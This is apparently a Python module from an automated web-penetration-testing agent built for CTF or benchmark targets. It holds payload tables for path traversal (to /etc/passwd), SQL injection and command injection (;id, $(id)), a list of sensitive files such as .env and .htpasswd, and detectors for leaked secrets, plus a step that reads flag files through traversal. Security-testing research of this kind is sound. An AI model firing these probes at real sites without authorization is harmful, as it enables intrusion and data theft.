"""Domain knowledge that maps the web-pentest planner's actions onto HTTP interactions.

The planner (Fast Downward) decides *which* vulnerability class to pursue; this module is the
deterministic, LLM-free half of the "perception + grounding" layer:

* **recon / enumeration probes** – concrete :class:`WebProbe` requests that map the site and probe a
  vulnerability class (sensitive-file fetches, traversal payloads, a ``'`` SQL-error probe, …), some
  static and some derived from the discovered :class:`Surface`;
* **detectors** – ``detect(responses) -> (vector_found, evidence)`` read the concatenated HTTP
  responses and decide whether the class looks exploitable (an exposed resource, a leaked
  ``/etc/passwd``, a SQL error, ``uid=`` output …); and
* **grounding** – ``ground(evidence, surface, ctx) -> [WebProbe]`` craft the follow-up request(s)
  for the unambiguous cases.

Flag detection is cross-cutting (any response may contain a flag) and lives in the use-case, not
here. Everything in this module is pure and is unit-tested without a target or an LLM; the use-case
consults the LLM only when a detector is uncertain or ``ground`` returns nothing — never to decide
*which class to attack*, which is the planner's job.
"""

import re
from dataclasses import dataclass, field
from typing import Callable, List, Optional, Set, Tuple


# ==================================================================================================
# request model + discovered surface
# ==================================================================================================
@dataclass(frozen=True)
class WebProbe:
    """One HTTP request to issue against the target (host is fixed by the HTTPRequest capability)."""

    method: str = "GET"
    path: str = "/"
    query: Optional[str] = None
    body: Optional[str] = None
    headers: Optional[tuple] = None  # tuple of (k, v) pairs so the probe stays hashable/frozen

    def header_dict(self) -> Optional[dict]:
        return dict(self.headers) if self.headers else None

    def describe(self) -> str:
        q = f"?{self.query}" if self.query else ""
        return f"{self.method} {self.path}{q}"


@dataclass
class Surface:
    """What recon discovered about the target, used to derive probes and to prompt the LLM.

    ``paths`` are discovered URL paths, ``params`` discovered query/form parameter names, and
    ``numeric_params`` the (name, value) pairs where the value is numeric (IDOR candidates). ``raw``
    is the concatenated recon response text handed to the LLM for grounding.
    """

    paths: Set[str] = field(default_factory=set)
    params: Set[str] = field(default_factory=set)
    numeric_params: Set[Tuple[str, str]] = field(default_factory=set)
    raw: str = ""


@dataclass
class WebContext:
    host: str


Detector = Callable[[str], Tuple[bool, str]]
Grounder = Callable[[str, Surface, WebContext], List[WebProbe]]


@dataclass
class WebCategory:
    name: str
    exploit_action: str
    static_probes: List[WebProbe]
    detect: Detector
    surface_probes: Optional[Callable[[Surface], List[WebProbe]]] = None
    ground: Optional[Grounder] = None
    llm_perception_fallback: bool = False

    @property
    def enum_action(self) -> str:
        return f"enumerate-{self.name}"

    @property
    def vec(self) -> str:
        return f"vec-{self.name}"

    @property
    def enum_fact(self) -> str:
        return f"enum-{self.name}"

    @property
    def exhausted_fact(self) -> str:
        return f"exhausted-{self.name}"

    def probes(self, surface: Surface) -> List[WebProbe]:
        out = list(self.static_probes)
        if self.surface_probes:
            out += self.surface_probes(surface)
        return _dedup_probes(out)


# ==================================================================================================
# flags + recon
# ==================================================================================================
def flag_regex(flag_template: str) -> re.Pattern:
    """Build a flag-detection regex from the configured template.

    ``FLAG.{flag}.GALF`` -> ``FLAG\\.(.+?)\\.GALF``. If the template has no ``{flag}`` placeholder the
    whole template is matched literally. Used to spot a flag in any HTTP response so it can be
    submitted immediately (the real XBOW/benchmark flag format is passed via --flag_template)."""
    if "{flag}" in flag_template:
        left, right = flag_template.split("{flag}", 1)
        return re.compile(re.escape(left) + r"(.+?)" + re.escape(right))
    return re.compile(re.escape(flag_template))


def find_flags(text: str, pattern: re.Pattern) -> List[str]:
    """Return the full flag strings (not just the capture group) found in ``text``, de-duplicated."""
    seen: List[str] = []
    for m in pattern.finditer(text or ""):
        if m.group(0) not in seen:
            seen.append(m.group(0))
    return seen


RECON_PROBES: List[WebProbe] = [
    WebProbe("GET", "/"),
    WebProbe("GET", "/robots.txt"),
    WebProbe("GET", "/sitemap.xml"),
]

_HREF = re.compile(r"""(?:href|src|action)\s*=\s*["']([^"'#?]+)""", re.IGNORECASE)
_QUERY_PARAM = re.compile(r"""[?&]([A-Za-z_][A-Za-z0-9_]*)=([^&'"\s]*)""")
_FORM_FIELD = re.compile(r"""<(?:input|textarea|select)[^>]*\bname\s*=\s*["']([^"']+)""", re.IGNORECASE)
_PATH_IN_TEXT = re.compile(r"(/[A-Za-z0-9_\-./]+)")


def parse_surface(text: str) -> Surface:
    """Extract paths, parameter names and numeric (IDOR candidate) params from recon responses."""
    surface = Surface(raw=text)
    for m in _HREF.finditer(text):
        link = m.group(1)
        if link.startswith(("http://", "https://", "mailto:", "javascript:")):
            continue
        path = link if link.startswith("/") else "/" + link
        surface.paths.add(path.split("?")[0])
    for m in _QUERY_PARAM.finditer(text):
        name, value = m.group(1), m.group(2)
        surface.params.add(name)
        if value.isdigit():
            surface.numeric_params.add((name, value))
    for m in _FORM_FIELD.finditer(text):
        surface.params.add(m.group(1))
    # robots.txt / sitemap style disallow/loc lines also reveal paths
    for line in text.splitlines():
        line = line.strip()
        if line.lower().startswith(("disallow:", "allow:")):
            p = line.split(":", 1)[1].strip()
            if p.startswith("/"):
                surface.paths.add(p.split("?")[0])
    return surface


# ==================================================================================================
# payload tables
# ==================================================================================================
COMMON_PARAMS = ["id", "file", "page", "path", "name", "user", "q", "search", "view", "doc", "cat", "item"]

SENSITIVE_PATHS = [
    "/.git/HEAD", "/.git/config", "/.env", "/.env.bak", "/.env.local",
    "/config.php.bak", "/config.php~", "/config.json", "/settings.py",
    "/backup.zip", "/backup.tar.gz", "/db.sql", "/dump.sql",
    "/.htpasswd", "/.htaccess", "/.svn/entries", "/.DS_Store",
    "/server-status", "/phpinfo.php", "/info.php", "/debug", "/.well-known/security.txt",
    "/composer.json", "/package.json", "/wp-config.php.bak", "/admin", "/api", "/.bash_history",
]

TRAVERSAL_PAYLOADS = [
    "../../../../../../etc/passwd",
    "....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "/etc/passwd",
    "php://filter/convert.base64-encode/resource=index",
]

ADMIN_PATHS = ["/admin", "/admin/", "/admin.php", "/administrator", "/manage", "/dashboard", "/panel", "/login"]

SQLI_PAYLOADS = ["'", "\"", "1' OR '1'='1", "1) OR (1=1-- -"]
CMDI_PAYLOADS = [";id", "|id", "$(id)", "`id`", "& id"]

# response signatures
_SQL_ERRORS = re.compile(
    r"(SQL syntax|mysql_fetch|mysqli|ORA-\d{5}|SQLite3?::|PostgreSQL.*ERROR|unterminated quoted string|"
    r"Warning.*\Wpg_|Microsoft OLE DB Provider for SQL Server|Unclosed quotation mark)",
    re.IGNORECASE,
)
_PASSWD_LEAK = re.compile(r"root:.*?:0:0:", re.MULTILINE)
_WININI_LEAK = re.compile(r"\[(?:fonts|extensions|mci extensions)\]", re.IGNORECASE)
_UID_OUT = re.compile(r"\buid=\d+\(")
_SECRET_MARKERS = re.compile(
    r"(BEGIN (?:RSA |OPENSSH |EC )?PRIVATE KEY|DB_PASSWORD|AWS_SECRET|-----BEGIN|ref:\s*refs/heads|"
    r"Index of /|\[core\]\s*\n\s*repositoryformatversion)",
    re.IGNORECASE,
)


def _status_ok(response: str) -> bool:
    first = response.splitlines()[0] if response else ""
    m = re.search(r"HTTP/\d\.\d\s+(\d{3})", first)
    return bool(m) and m.group(1)[0] in ("2", "3")


# ==================================================================================================
# detectors
# ==================================================================================================
def detect_info_disclosure(responses: str) -> Tuple[bool, str]:
    m = _SECRET_MARKERS.search(responses)
    if m:
        return True, m.group(0)
    # a 200 on a clearly-sensitive path is itself the signal
    for marker in (".git", ".env", "backup", ".sql", "phpinfo", ".htpasswd"):
        if marker in responses and _SECRET_MARKERS.search(responses):
            return True, marker
    return False, ""


def detect_path_traversal(responses: str) -> Tuple[bool, str]:
    m = _PASSWD_LEAK.search(responses) or _WININI_LEAK.search(responses)
    if m:
        return True, m.group(0)
    return False, ""


def detect_sqli(responses: str) -> Tuple[bool, str]:
    m = _SQL_ERRORS.search(responses)
    if m:
        return True, m.group(0)
    return False, ""


def detect_command_injection(responses: str) -> Tuple[bool, str]:
    m = _UID_OUT.search(responses)
    if m:
        return True, m.group(0)
    return False, ""


def detect_auth_bypass(responses: str) -> Tuple[bool, str]:
    # a protected area that responds 200 to an unauthenticated forced-browse is the deterministic
    # signal; subtler token/cookie bypasses are left to the LLM fallback.
    blocks = responses.split(">>> ")
    for block in blocks:
        if any(ap in block.split("\n", 1)[0] for ap in ("/admin", "/dashboard", "/manage", "/panel")):
            if _status_ok(block.split("\n", 1)[-1]) and re.search(r"(?i)(admin|dashboard|logout|welcome)", block):
                return True, block.split("\n", 1)[0].strip()
    return False, ""


def detect_idor(responses: str) -> Tuple[bool, str]:
    # IDOR is defined by *differential* access to other objects, which a single regex cannot judge;
    # perception for this class is deferred to the LLM (and to the cross-cutting flag scan).
    return False, ""


# ==================================================================================================
# surface-derived enumeration probes
# ==================================================================================================
def _param_probes(surface: Surface, payloads: List[str], limit: int = 20) -> List[WebProbe]:
    params = list(dict.fromkeys(list(surface.params) + COMMON_PARAMS))
    targets = sorted(surface.paths) or ["/"]
    out: List[WebProbe] = []
    for path in targets:
        for param in params:
            for payload in payloads:
                out.append(WebProbe("GET", path, query=f"{param}={payload}"))
                if len(out) >= limit:
                    return out
    return out


def info_disclosure_probes(surface: Surface) -> List[WebProbe]:
    extra = [WebProbe("GET", p) for p in sorted(surface.paths) if p.endswith((".bak", "~", ".old", ".zip", ".sql"))]
    return extra


def traversal_probes(surface: Surface) -> List[WebProbe]:
    return _param_probes(surface, TRAVERSAL_PAYLOADS, limit=24)


def sqli_probes(surface: Surface) -> List[WebProbe]:
    return _param_probes(surface, SQLI_PAYLOADS, limit=20)


def cmdi_probes(surface: Surface) -> List[WebProbe]:
    return _param_probes(surface, CMDI_PAYLOADS, limit=20)


def idor_probes(surface: Surface) -> List[WebProbe]:
    out: List[WebProbe] = []
    for name, value in sorted(surface.numeric_params):
        base = int(value)
        for candidate in {0, 1, 2, 3, base - 1, base + 1}:
            if candidate >= 0:
                # probe against any path that carried the param, else root
                for path in (sorted(surface.paths) or ["/"]):
                    out.append(WebProbe("GET", path, query=f"{name}={candidate}"))
    return out[:24]


# ==================================================================================================
# grounding (deterministic follow-ups; most web exploits are LLM-grounded)
# ==================================================================================================
def ground_path_traversal(evidence: str, surface: Surface, ctx: WebContext) -> List[WebProbe]:
    # The probe that leaked /etc/passwd already proved it; re-issue the most promising traversal to
    # pull a flag-bearing file. Deterministic recipe: read common flag/secret files via the first
    # vulnerable-looking param/path. The cross-cutting flag scan catches the flag in the response.
    params = list(dict.fromkeys(list(surface.params) + COMMON_PARAMS))
    files = ["../../../../../../flag", "../../../../../../flag.txt", "../../../../../../etc/passwd"]
    targets = sorted(surface.paths) or ["/"]
    out: List[WebProbe] = []
    for path in targets[:3]:
        for param in params[:3]:
            for f in files:
                out.append(WebProbe("GET", path, query=f"{param}={f}"))
    return out[:12]


# ==================================================================================================
# registry
# ==================================================================================================
def build_web_categories() -> List[WebCategory]:
    return [
        WebCategory(
            name="info-disclosure",
            exploit_action="exploit-info-disclosure",
            static_probes=[WebProbe("GET", p) for p in SENSITIVE_PATHS],
            surface_probes=info_disclosure_probes,
            detect=detect_info_disclosure,
            ground=None,  # the leaking fetch usually already carries the flag; LLM for follow-ups
            llm_perception_fallback=True,
        ),
        WebCategory(
            name="path-traversal",
            exploit_action="exploit-path-traversal",
            static_probes=[WebProbe("GET", "/", query=f"file={p}") for p in TRAVERSAL_PAYLOADS],
            surface_probes=traversal_probes,
            detect=detect_path_traversal,
            ground=ground_path_traversal,
        ),
        WebCategory(
            name="idor",
            exploit_action="exploit-idor",
            static_probes=[],
            surface_probes=idor_probes,
            detect=detect_idor,
            ground=None,
            llm_perception_fallback=True,
        ),
        WebCategory(
            name="auth-bypass",
            exploit_action="exploit-auth-bypass",
            static_probes=[WebProbe("GET", p) for p in ADMIN_PATHS],
            surface_probes=None,
            detect=detect_auth_bypass,
            ground=None,
            llm_perception_fallback=True,
        ),
        WebCategory(
            name="sqli",
            exploit_action="exploit-sqli",
            static_probes=[],
            surface_probes=sqli_probes,
            detect=detect_sqli,
            ground=None,  # UNION/boolean extraction is target-specific -> LLM grounding
        ),
        WebCategory(
            name="command-injection",
            exploit_action="exploit-command-injection",
            static_probes=[],
            surface_probes=cmdi_probes,
            detect=detect_command_injection,
            ground=None,  # reading the flag file via the injection -> LLM grounding
        ),
    ]


def web_categories_by_enum_action(cats: List[WebCategory]) -> dict:
    return {c.enum_action: c for c in cats}


def web_categories_by_exploit_action(cats: List[WebCategory]) -> dict:
    return {c.exploit_action: c for c in cats}


def _dedup_probes(probes: List[WebProbe]) -> List[WebProbe]:
    seen = set()
    out = []
    for p in probes:
        if p not in seen:
            seen.add(p)
            out.append(p)
    return out
